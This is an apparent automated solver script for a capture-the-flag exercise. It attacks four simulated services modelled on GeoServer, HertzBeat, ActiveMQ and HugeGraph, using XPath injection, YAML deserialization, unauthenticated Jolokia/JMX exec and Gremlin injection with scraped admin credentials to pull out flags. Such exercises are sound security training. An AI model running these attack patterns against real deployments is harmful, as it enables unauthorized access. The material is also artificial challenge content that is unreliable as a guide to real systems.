import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).resolve().parent))
import common as C
from common import *
import base64
import re
import urllib.parse

ZONE = 5
ROUTER = "b3-router"
SERVICES = {"b3-geoserver", "b3-hertzbeat", "b3-activemq", "b3-hugegraph"}


def solve_xpath_injection(fid, base, call):
    st, cap = call(base + "?request=GetCapabilities")
    s = str(cap)
    layer = re.search(r"<Layer>([^<]+)</Layer>", s).group(1)
    fn = re.search(r"<Function>([^<]+)</Function>", s).group(1)
    m = re.search(r"context=([^ ]+)", s)
    ctx = m.group(1) if m else ""
    st, schema = call(base + "?request=DescribeFeatureType&typeName=" +
                      urllib.parse.quote(layer, safe=""))
    prop = re.search(r'name="([^"]+)"', str(schema)).group(1)
    q = ("request=GetPropertyValue&typeName=%s&valueReference=%s" %
         (urllib.parse.quote(layer, safe=""),
          urllib.parse.quote(prop + "/" + fn, safe="")))
    st, r = call(base + "?" + q, "GET", {"X-Challenge-Context": ctx})
    return find_flag(r)


def solve_yaml_deser(fid, base, call):
    st, dash = call(base + "/dashboard")
    s = str(dash)
    api = re.search(r'API_KEY="([^"]+)"', s).group(1)
    m = re.search(r'CONTEXT="([^"]+)"', s)
    ctx = m.group(1) if m else ""
    st, tpl = call(base + "/api/monitors/import/template", "GET",
                   {"X-Api-Key": api})
    body = "!!%s %s" % (tpl["monitorType"], tpl["nonce"])
    st, r = call(base + "/api/monitors/import", "POST",
                 {"X-Api-Key": api, "X-Challenge-Context": ctx,
                  "Content-Type": "text/plain"}, body)
    return find_flag(r)


def solve_unauth_jmx(fid, base, call):
    st, meta = call(base + "/api/meta")
    origin = meta["origin"]
    ctx = meta["context"]
    st, lst = call(base + "/api/jolokia/list", "GET", {"Origin": origin})
    name = lst["mbeans"][0]["name"]
    st, r = call(base + "/api/jolokia/exec", "POST",
                 {"Origin": origin, "X-Challenge-Context": ctx},
                 {"mbean": name})
    raw = base64.b64decode(r["value"]).decode("utf-8", "replace")
    return find_flag(raw)


def solve_groovy_injection(fid, base, call):
    st, js = call(base + "/config.js")
    s = str(js)
    tok = re.search(r'AUTH="admin:([^"]+)"', s).group(1)
    m = re.search(r'CONTEXT="([^"]+)"', s)
    ctx = m.group(1) if m else ""
    auth = "Basic " + base64.b64encode(("admin:" + tok).encode()).decode()
    st, g = call(base + "/graphs", "GET", {"Authorization": auth})
    graph = g["graphs"][0]
    if g.get("context"):
        ctx = g["context"]
    st, sch = call(base + "/graphs/%s/schema" % graph, "GET",
                   {"Authorization": auth})
    label = sch["labels"][0]
    field = sch["properties"][0]
    q = "g.V().hasLabel('%s').values('%s')" % (label, field)
    st, r = call(base + "/graphs/%s/gremlin" % graph, "POST",
                 {"Authorization": auth, "X-Challenge-Context": ctx},
                 {"gremlin": q})
    return find_flag(r)


SOLVERS = {
    "xpath_injection": solve_xpath_injection,
    "yaml_deser": solve_yaml_deser,
    "unauth_jmx": solve_unauth_jmx,
    "groovy_injection": solve_groovy_injection,
}


def solve(meta):
    for m in sorted([x for x in meta if x["svc"] in SERVICES],
                    key=lambda x: int(x["id"][4:])):
        call = branch_call(ZONE, ROUTER, m["svc"])
        try:
            f = SOLVERS[m["kind"]](m["id"], m["path"], call)
            if f:
                C.RESULTS[m["id"]] = f
        except Exception as exc:
            print("ERR", m["id"], m["svc"], repr(exc))
